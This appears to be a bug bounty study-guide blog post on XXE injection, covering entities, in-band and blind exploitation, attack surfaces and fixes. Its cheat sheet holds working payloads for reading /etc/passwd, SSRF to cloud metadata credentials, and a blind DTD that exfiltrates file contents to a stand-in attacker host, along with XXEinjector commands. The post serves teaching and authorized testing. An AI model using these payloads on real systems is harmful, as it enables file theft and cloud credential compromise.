---
mermaid: true
title: "Bug Bounty Bootcamp: Part 15 - XML External Entity (XXE)"
date: 2026-12-29 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, xxe, xml, file-disclosure, ssrf, web-security, vickie-li]
description: "Making an XML parser read files and reach internal services. A study guide built from Chapter 15 of Vickie Li's Bug Bounty Bootcamp: what XML entities and DTDs are, how XXE lets you read local files and perform SSRF, in-band vs blind (out-of-band) exfiltration, finding XXE in file uploads and APIs (SVG, DOCX, SAML), escalating impact, and the fix — disable external entities and DTDs. Expanded with diagrams and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-15-cover.png
  alt: "Bug Bounty Bootcamp Part 15 - XML External Entity (XXE)"
series: "Bug Bounty Bootcamp"
toc: true
---

XML supports a feature called **entities** — placeholders defined in a Document Type Definition (DTD) that the parser expands. *External* entities can point at a URL or a local file, and a parser that resolves them while processing attacker-supplied XML will happily **read server files** or **make network requests** on command. That's **XML External Entity (XXE)** injection: file disclosure, SSRF, and sometimes more. This part covers entities and DTDs, in-band and blind exfiltration, where XXE hides (SVG, DOCX, SAML, APIs), how to escalate it, and how to shut it off.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- **XXE** abuses an XML parser configured to resolve **external entities**, letting an attacker read local files or make the server send requests.
- The vulnerable feature is **DTD + external entities**; the fix is to **disable DTDs/external entities** in the parser.
- **In-band XXE** reflects file contents in the response; **blind/out-of-band XXE** exfiltrates via an external DTD and a network callback.
- XXE enables **local file read** (`/etc/passwd`, config, secrets), **SSRF** (reach internal services and cloud metadata), and occasionally **DoS** (billion laughs) or RCE via `expect://`.
- It hides anywhere XML is parsed: SOAP/REST APIs, **file uploads** (SVG, DOCX/XLSX, SVG-in-image), **SAML**, RSS/feeds, and config imports.
- Confirm blind XXE and SSRF with **out-of-band** detection (Collaborator).
- Defenses: **disable external entity resolution and DTD processing**, patch parsers, and avoid XML where JSON suffices.

---

## What are XML entities and DTDs?

An XML document can declare entities in a DTD — reusable values. A normal (internal) entity is just text:

```xml
<!DOCTYPE foo [ <!ENTITY name "Vickie"> ]>
<user>&name;</user>   <!-- expands to Vickie -->
```

An **external** entity, though, tells the parser to fetch content from a URI — a file path or a URL — and inline it:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<user>&xxe;</user>    <!-- parser inlines the file's contents -->
```

If the application echoes that element back, you've read a server file. If the URI is `http://internal/...`, the parser just performed an SSRF.

```mermaid
flowchart LR
    A["Attacker XML with external entity"] --> P["XML parser resolves &xxe;"]
    P --> F["file:///etc/passwd (read file)"]
    P --> U["http://169.254.169.254 (SSRF)"]
    F --> R["Contents inlined -> reflected in response"]
    U --> M["Internal service / metadata reached"]
```

---

## In-band vs blind (out-of-band) XXE

```mermaid
flowchart TD
    XXE["XXE"] --> INB["In-band: response reflects<br/>the entity's content"]
    XXE --> BLIND["Blind: no reflection"]
    BLIND --> OOB["Out-of-band exfiltration via<br/>external DTD + callback"]
    BLIND --> ERR["Error-based: force parser error<br/>that leaks file content"]
```

- **In-band** — the app includes the parsed value in its response, so the file's contents come straight back. Easiest to confirm.
- **Blind / out-of-band** — nothing is reflected. You host an **external DTD** on your server that defines a parameter entity which reads a local file and then requests it back to you as part of a URL — so the data is exfiltrated to your logs. A simpler first step is just making the parser hit your Collaborator to prove the parser resolves external entities at all.
- **Error-based** — provoke a parser error whose message embeds the file content you targeted.

A minimal blind OOB flow:

```xml
<!DOCTYPE foo [
  <!ENTITY % ext SYSTEM "http://attacker.com/evil.dtd">
  %ext;
]>
```

where `evil.dtd` defines a parameter entity that reads a file and sends it to `http://attacker.com/?data=...`.

> **Prove the parser resolves external entities first.** Before building a full exfiltration DTD, point an entity at your Collaborator. A single DNS/HTTP callback confirms XXE even when nothing is reflected — then escalate to file read or SSRF.
{: .prompt-tip }

---

## Where does XXE hide?

Anywhere XML is parsed — which is more places than people expect:

| Surface | How XXE sneaks in |
| --- | --- |
| SOAP / XML APIs | Direct XML request bodies |
| REST APIs | Send `Content-Type: application/xml` even if JSON is default |
| **File uploads** | **SVG** images, **DOCX/XLSX/PPTX** (zipped XML), SVG avatars, XML config imports |
| **SAML** | Assertions are XML; parsers may resolve entities |
| Feeds / sitemaps | RSS/Atom, XML sitemaps |
| SVG rendering / PDF generation | XML processed server-side to rasterize |

> **Try switching JSON to XML.** An API that accepts JSON may also accept XML if you change `Content-Type` and send an XML body. If it does — and the parser resolves entities — you've found XXE on an endpoint that never looked XML-based.
{: .prompt-info }

---

## How do you find and exploit XXE?

1. **Find XML input** — direct bodies, or uploads/formats that are XML under the hood (SVG, DOCX).
2. **Inject a test entity** — an internal entity first (does expansion work?), then an external one pointing at your Collaborator (does it fetch?).
3. **Read a file** in-band (`file:///etc/passwd`) if content is reflected.
4. **Go blind/OOB** with an external DTD if nothing reflects.
5. **Pivot to SSRF** — point entities at internal hosts and cloud metadata.

```mermaid
flowchart LR
    FIND["Find XML parsing"] --> TEST["Inject external entity -> Collaborator"]
    TEST --> OK{"Callback?"}
    OK -->|"Yes"| READ["Read files / SSRF internal"]
    OK -->|"No"| ENC["Try CDATA/param-entity tricks,<br/>parameter entities, different surfaces"]
    READ --> IMPACT["File disclosure / metadata creds"]
```

---

## How do you escalate XXE?

```mermaid
flowchart LR
    XXE["XXE"] --> FILE["Local file read<br/>(secrets, keys, config)"]
    XXE --> SSRF3["SSRF -> internal + metadata"]
    SSRF3 --> CRED["Cloud IAM credentials"]
    XXE --> DOS["Billion laughs DoS"]
    XXE --> RCE2["expect:// -> RCE (PHP, if enabled)"]
    FILE --> CHAIN["Chain leaked secrets into deeper access"]
```

- **File read** — application source, config files, `.env`, private keys, SSH keys; these often chain into further compromise.
- **SSRF** — reach internal services and the metadata endpoint (same prize as Part 13).
- **DoS** — the "billion laughs" entity-expansion bomb (test carefully/never on production).
- **RCE** — rare, but PHP's `expect://` wrapper (when enabled) turns XXE into command execution.

> **Don't run the DoS payload on live targets.** The billion-laughs/entity-expansion bomb can crash the service. Note the possibility and demonstrate benign file read or SSRF instead; a crashed target is an incident, not a tidy PoC.
{: .prompt-warning }

---

## How is XXE prevented?

```mermaid
flowchart TD
    PARSE["XML parsing"] --> DISABLE["Disable DTDs + external entities<br/>(the real fix)"]
    PARSE --> SAFECFG["Use parser-safe config<br/>(FEATURE_SECURE_PROCESSING, no DOCTYPE)"]
    PARSE --> JSON2["Prefer JSON where possible"]
    DISABLE --> SAFE["No external resolution -> no XXE"]
    SAFECFG --> SAFE
```

- **Disable DTDs and external entity resolution** in the parser — the single effective fix (e.g. `disallow-doctype-decl`, disabling `external-general-entities` and `external-parameter-entities`).
- **Use the parser's secure-processing mode** and keep libraries patched; many modern parsers are safe by default but get reconfigured insecurely.
- **Prefer JSON** when XML isn't required, and validate/limit uploaded file types.
- **Least privilege and segmentation** limit what a successful XXE can read or reach.

---

## Tools of the Trade

| Tool | Role |
| --- | --- |
| **Burp Repeater / Scanner** | Inject entities; Scanner detects many XXE automatically |
| **interactsh / Collaborator** | Prove entity resolution + blind OOB exfiltration |
| **XXEinjector** | Automates file read + OOB exfiltration via external DTD |
| **oxml_xxe** | Builds malicious DOCX/XLSX/PPTX/SVG with embedded XXE |
| **docem** | Embeds XXE/XSS payloads into Office documents at scale |
| **PayloadsAllTheThings — XXE** | Payload reference incl. parameter-entity tricks |

```mermaid
flowchart LR
    SURF["Find XML parsing (body/upload/SAML/SVG)"] --> TEST["Inject external entity -> interactsh"]
    TEST --> HIT{"Callback?"}
    HIT -->|"Yes, reflected"| INB["In-band file read"]
    HIT -->|"Yes, blind"| DTD["Host evil.dtd -> OOB exfil (XXEinjector)"]
    HIT -->|"No"| SWITCH["Switch JSON->XML / try oxml_xxe upload"]
    SWITCH --> TEST
    INB --> SSRF["Pivot: internal + metadata"]
    DTD --> SSRF
```

> **If it accepts JSON, try XML.** Flip `Content-Type: application/json` to `application/xml` and send an XML body — many parsers are wired up behind endpoints that look purely JSON, and that's where undiscovered XXE hides.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

In-band file read (reflected):

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root><data>&xxe;</data></root>
```

Prove resolution (blind, first step) and SSRF:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://PAYLOAD.oast.fun/x"> ]>
<root><data>&xxe;</data></root>

<!-- SSRF to cloud metadata -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/"> ]>
```

Blind OOB exfiltration via external DTD — host `evil.dtd` on your server:

```xml
<!-- evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://PAYLOAD.oast.fun/?d=%file;'>">
%eval;
%exfil;
```

```xml
<!-- request body -->
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY % ext SYSTEM "http://your.server/evil.dtd"> %ext; ]>
<root>x</root>
```

Automated + Office/SVG uploads:

```bash
python XXEinjector.py --host=your.server --path=/etc/passwd --file=request.txt --oob=http
python oxml_xxe/tool.py                    # inject XXE into docx/xlsx/svg, then upload
```

> Don't fire the "billion laughs" entity-expansion bomb at production — it can crash the service. Demonstrate file read / SSRF instead.
{: .prompt-warning }

---

## Good Practice and Common Pitfalls

- **Look past obvious XML** — SVG, DOCX/XLSX, SAML, and content-type switching all hide XXE.
- **Prove resolution with a callback first**, then escalate — don't assume "no reflection" means "not vulnerable."
- **Use parameter entities and external DTDs** for blind cases; many real XXEs are blind.
- **Target secrets, then SSRF/metadata** — that's where impact (and payouts) live.
- **Never fire the entity-expansion bomb at production** — demonstrate safely.
- **Report clearly** — the injected XML, the surface, and the proof (reflected file content or OOB callback with exfiltrated data).

---

## Hands-On Practice

- Complete PortSwigger Academy **XXE** labs: file read, SSRF, blind out-of-band exfiltration, and XXE via file upload (SVG).
- Confirm entity resolution by pointing an external entity at a **Collaborator** host.
- Read a file in-band (`/etc/hostname`) in a lab, then repeat blind using an **external DTD** that exfiltrates to your server.
- Switch a JSON API request to `Content-Type: application/xml` with an XML body and test for XXE.
- Reconfigure a parser to **disallow DOCTYPE/external entities** and verify the exploit fails.

---

## Frequently Asked Questions

**What is XXE in one sentence?**  
It's an injection bug where an XML parser configured to resolve external entities processes attacker-supplied XML, letting the attacker make the parser read local files or send network requests on the server's behalf. The vulnerability lives in the parser's handling of DTDs and external entities, not in the XML data itself.

**What's the difference between in-band and blind XXE?**  
In-band XXE reflects the resolved entity's content directly in the application's response, so you can read a file and see it come straight back — the easiest case to confirm and exploit. Blind (out-of-band) XXE returns nothing visible, so you host an external DTD that reads a file and exfiltrates it via a network request to a server you control, reading the data from your logs. Before building full exfiltration, a single Collaborator callback confirms the parser resolves external entities at all.

**Where do I look for XXE if the app uses JSON APIs?**  
Try switching the content type: many APIs that default to JSON will also parse an XML body if you send `Content-Type: application/xml`. Beyond that, XXE hides in file uploads that are XML under the hood — SVG images, Office documents (DOCX/XLSX/PPTX are zipped XML), SVG avatars — and in SAML assertions, RSS/Atom feeds, XML sitemaps, and server-side SVG/PDF rendering. Any place XML is parsed is a candidate.

**How does XXE lead to SSRF or cloud compromise?**  
An external entity's URI can be an internal URL instead of a file path. When the parser resolves it, the server makes a request to that internal address — classic SSRF. Point it at the cloud metadata endpoint (`169.254.169.254`) and you may retrieve temporary IAM credentials, pivoting from a web bug to infrastructure access. So XXE is both a file-disclosure primitive and an SSRF primitive in one.

**What's the correct fix for XXE?**  
Disable DTD processing and external entity resolution in the XML parser — that eliminates the class entirely. Use the parser's secure-processing features (for example disallowing DOCTYPE declarations and turning off external general and parameter entities), keep the XML libraries patched, and prefer JSON when XML isn't required. Network segmentation and least privilege further limit what a residual XXE could read or reach, but the primary control is turning external resolution off.

---

## Related

- **[Part 14: Insecure Deserialization](/posts/bug-bounty-bootcamp-part-14-insecure-deserialization/)** — the previous part; another "parser trusts attacker input" class.
- **[Part 13: Server-Side Request Forgery](/posts/bug-bounty-bootcamp-part-13-server-side-request-forgery-ssrf/)** — XXE is a common path to SSRF and metadata.
- **[Part 16: Template Injection](/posts/bug-bounty-bootcamp-part-16-template-injection/)** — the next injection class, into server-side template engines.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — XXE](https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity) — in-band, blind and OOB payloads.
* [PayloadsAllTheThings — XXE Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
* [PortSwigger — XXE labs](https://portswigger.net/web-security/all-labs#xml-external-entity-xxe-injection)
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — disclosed XXE-to-SSRF/file-read reports.
* [OWASP — XML External Entity Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html)
* [PortSwigger — XXE injection](https://portswigger.net/web-security/xxe) · [Blind XXE](https://portswigger.net/web-security/xxe/blind)
* [OWASP — XXE Processing](https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing)
* [CWE-611: Improper Restriction of XML External Entity Reference](https://cwe.mitre.org/data/definitions/611.html)

---

XXE abuses a parser that resolves *entities*. The next bug abuses an engine that evaluates *expressions*: **Template Injection**, where input that reaches a server-side template becomes code the template engine runs.
